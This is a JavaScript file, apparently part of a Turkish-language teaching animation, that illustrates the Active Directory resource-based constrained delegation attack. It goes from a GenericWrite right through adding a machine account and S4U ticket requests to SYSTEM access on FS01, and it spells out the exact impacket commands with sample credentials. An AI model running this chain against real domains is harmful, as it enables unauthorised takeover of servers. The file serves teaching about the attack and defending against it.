/* RBCD akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, el, op, pos, fade, alongPath, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc } = h;

  const Z = [
    {
      title: "Durum",
      hl: [[1]],
      rows: [
        [["elde          ", "t-m"], "jdoe (parola: Winter2025!)"],
        [["jdoe → FS01$  ", "t-m"], ["GenericWrite", "t-a"]],
        [["MAQ           ", "t-m"], "10"],
        [],
        [["hedef         ", "t-m"], "FS01'e Administrator olarak erişim"],
      ],
    },
    {
      title: "Yeni computer account · DC01",
      hl: [[0]],
      rows: [
        [["hesap      ", "t-m"], ["EVIL01$", "t-a"]],
        [["parola     ", "t-m"], "Evil2025!"],
        [["ekleyen    ", "t-m"], "jdoe"],
        [],
        [["MachineAccountQuota = 10:", "t-m"]],
        [["her kullanıcı 10 bilgisayar ekleyebilir.", "t-m"]],
      ],
    },
    {
      title: "LDAP · DC01:389",
      hl: [[1]],
      rows: [
        [["modify  ", "t-bold"], "CN=FS01,CN=Computers,DC=corp,DC=local"],
        [["  msDS-AllowedToActOnBehalfOfOtherIdentity", "t-a"]],
        ["    = EVIL01$'ın SID'i"],
        [],
        [["izin    ", "t-m"], "jdoe'nin GenericWrite yetkisi ", ["✓", "t-ok"]],
        [["FS01 artık EVIL01$'a güvenir.", "t-m"]],
      ],
    },
    {
      title: "S4U · DC01:88",
      hl: [[3]],
      rows: [
        [["1  ", "t-m"], ["S4U2Self   ", "t-bold"], "Administrator → EVIL01$"],
        [["2  ", "t-m"], ["S4U2Proxy  ", "t-bold"], "hedef cifs/fs01.corp.local"],
        [],
        [["KDC  ", "t-m"], "FS01$ EVIL01$'a güveniyor mu? ", ["✓", "t-ok"]],
        [["TGS-REP    ", "t-bold"], "Administrator → cifs/fs01"],
        [["           FS01$ key'iyle şifreli", "t-m"]],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["ticket  ", "t-m"], "Administrator → cifs/fs01"],
        [["$ ", "t-m"], "impacket-psexec -k -no-pass fs01.corp.local"],
        [["C:\\> ", "t-m"], "whoami"],
        [["nt authority\\system", "t-ok t-bold"]],
        [],
        [["Başlangıçta yalnızca bir yazma yetkisi vardı.", "t-m"]],
      ],
    },
  ];

  const DC = { x: 600, y: 196 };
  const FS = { x: 850, y: 196 };
  const ATTR = { x: 850, y: 290 };
  const RES_START = { x: 556, y: 214 };
  const RES_END = { x: 200, y: 214 };
  const SLOT = [{ x: 112, y: 404 }, { x: 240, y: 409 }, { x: 368, y: 409 }];

  const L = { req: $("lane-req"), res: $("lane-res") };
  const S = {
    att: $("n-att"), dc: $("n-dc"), fs: $("n-fs"), lanes: $("lanes"), laneLabel: $("lane-label"),
    loot: [$("loot-comp"), $("loot-self"), $("loot-proxy")], attr: $("fs-attr"),
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), fsOk: $("fs-ok"), dcOk: $("dc-ok"),
  };
  const setLane = (t) => { S.laneLabel.textContent = t; };
  const LOGIN = "Administrator olarak FS01'e giriş";

  function reset() {
    [S.att, S.dc, S.fs, S.lanes, ...S.loot, S.attr, S.arcG, S.fsOk, S.dcOk].forEach((n) => op(n, 0));
    S.fsOk.style.transform = "";
    S.arcLabel.textContent = "";
    op(S.arcLabel, 1);
    setLane("");
  }

  function send(label) {
    const p = pill(label);
    return alongPath(p, L.req, 1000).then(() => { p.remove(); ring(DC); });
  }

  async function back(node, slot, s0 = 0.75, s1 = 1) {
    pos(node, RES_START.x, RES_START.y, s0);
    op(node, 0);
    await fade(node, 1, 200);
    await alongPath(node, L.res, 1100, s0);
    await flyTo(node, RES_END, SLOT[slot], 700, { s0, s1, lift: 30 });
    node.remove();
    op(S.loot[slot], 1);
  }

  function laptop() {
    const g = el("g");
    el("use", { href: "#i-laptop", x: -30, y: -30, width: 60, height: 60 }, g);
    return g;
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: bir computer object'inde yazma yetkisi",
      body: "jdoe hesabının FS01 computer object'i üzerinde {{genericwrite|GenericWrite}} yetkisi var. Bu genelde sunucuyu domain'e ekleyen hesaptan ya da yanlış verilmiş bir ACL'den kalır. Domain'in {{maq|MachineAccountQuota}} değeri varsayılan olan 10.",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.fs, 0.35); op(S.lanes, 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.fs, 0.35, 500)),
          later(450, () => fade(S.lanes, 1, 600)),
        ]);
        fade(r.hl[1], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "Hesap ekle",
      title: "Yeni bir computer account eklenir",
      body: "S4U isteklerini yapabilmek için saldırganın parolasını bildiği bir hesaba ihtiyacı vardır. MachineAccountQuota sayesinde jdoe, domain'e EVIL01$ adında yeni bir computer account ekler ve parolasını kendisi belirler.",
      tech: "impacket-addcomputer -computer-name 'EVIL01$' -computer-pass 'Evil2025!' -dc-ip 10.0.0.10 corp.local/jdoe:'Winter2025!'",
      final() {
        setLane("SAMR · 445");
        op(S.loot[0], 1);
        renderZoom(Z[1]);
      },
      async play() {
        setLane("SAMR · 445");
        const r = renderZoom(Z[1], true);
        await send("addcomputer · EVIL01$");
        fade(r.hl[0], 1, 300);
        reveal(r, 160);
        await wait(300);
        await back(laptop(), 0, 0.8, 1);
      },
    },
    {
      short: "Attribute",
      title: "FS01, EVIL01$'a güvenecek şekilde ayarlanır",
      body: "jdoe, GenericWrite yetkisiyle FS01$ object'inin {{rbcdattr|msDS-AllowedToActOnBehalfOfOtherIdentity}} attribute'una EVIL01$'ı yazar. Bu attribute, hangi hesapların kullanıcılar adına FS01'e gelebileceğini belirler. Karar hedef bilgisayarda tutulduğu için domain admin yetkisi gerekmez.",
      tech: "impacket-rbcd -delegate-from 'EVIL01$' -delegate-to 'FS01$' -action write -dc-ip 10.0.0.10 corp.local/jdoe:'Winter2025!'",
      final() {
        setLane("LDAP · 389");
        op(S.attr, 1);
        renderZoom(Z[2]);
      },
      async play() {
        setLane("LDAP · 389");
        const r = renderZoom(Z[2], true);
        reveal(r.slice(0, 3), 200);
        fade(r.hl[1], 1, 300);
        await send("rbcd · FS01$");
        await wait(250);
        const p = pill("EVIL01$");
        p.classList.add("err");
        pos(p, DC.x, DC.y);
        await flyTo(p, DC, ATTR, 900, { lift: 50 });
        p.remove();
        op(S.attr, 1);
        ring(FS);
        await reveal(r.slice(3), 220);
      },
    },
    {
      short: "S4U",
      title: "Administrator adına FS01 ticket'ı",
      body: "EVIL01$ önce {{s4u2self|S4U2Self}} ile Administrator adına kendine ticket alır, sonra {{s4u2proxy|S4U2Proxy}} ile bu ticket'ı gösterip cifs/fs01 için ticket ister. KDC bu kez isteyen hesabın değil, FS01$'ın attribute'una bakar. EVIL01$ listede olduğu için ticket verilir.",
      tech: "impacket-getST -spn cifs/fs01.corp.local -impersonate Administrator -dc-ip 10.0.0.10 corp.local/'EVIL01$':'Evil2025!'",
      final() {
        setLane("Kerberos · 88");
        op(S.loot[1], 1); op(S.loot[2], 1);
        renderZoom(Z[3]);
      },
      async play() {
        setLane("Kerberos · 88");
        const r = renderZoom(Z[3], true);
        fade(r[0], 1, 300);
        await send("S4U2Self");
        await wait(300);
        await back(ticket("c-acc"), 1);
        fade(r[1], 1, 300);
        await send("S4U2Proxy");
        ring(FS);
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2), 220);
        await back(ticket("c-acc"), 2);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "Ticket saldırganın oturumuna yüklenir ve FS01'e Administrator olarak bağlanılır. Tek bir computer object üzerindeki yazma yetkisi, o bilgisayarda tam yetkiye dönüştü.",
      tech: "impacket-psexec -k -no-pass fs01.corp.local",
      final() {
        setLane("");
        op(S.fs, 1); op(S.arcG, 1); op(S.fsOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[4]);
      },
      async play() {
        setLane("");
        const r = renderZoom(Z[4], true);
        fade(S.fs, 1, 600);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(FS, "ok");
        await pop(S.fsOk);
        fade(r.hl[3], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
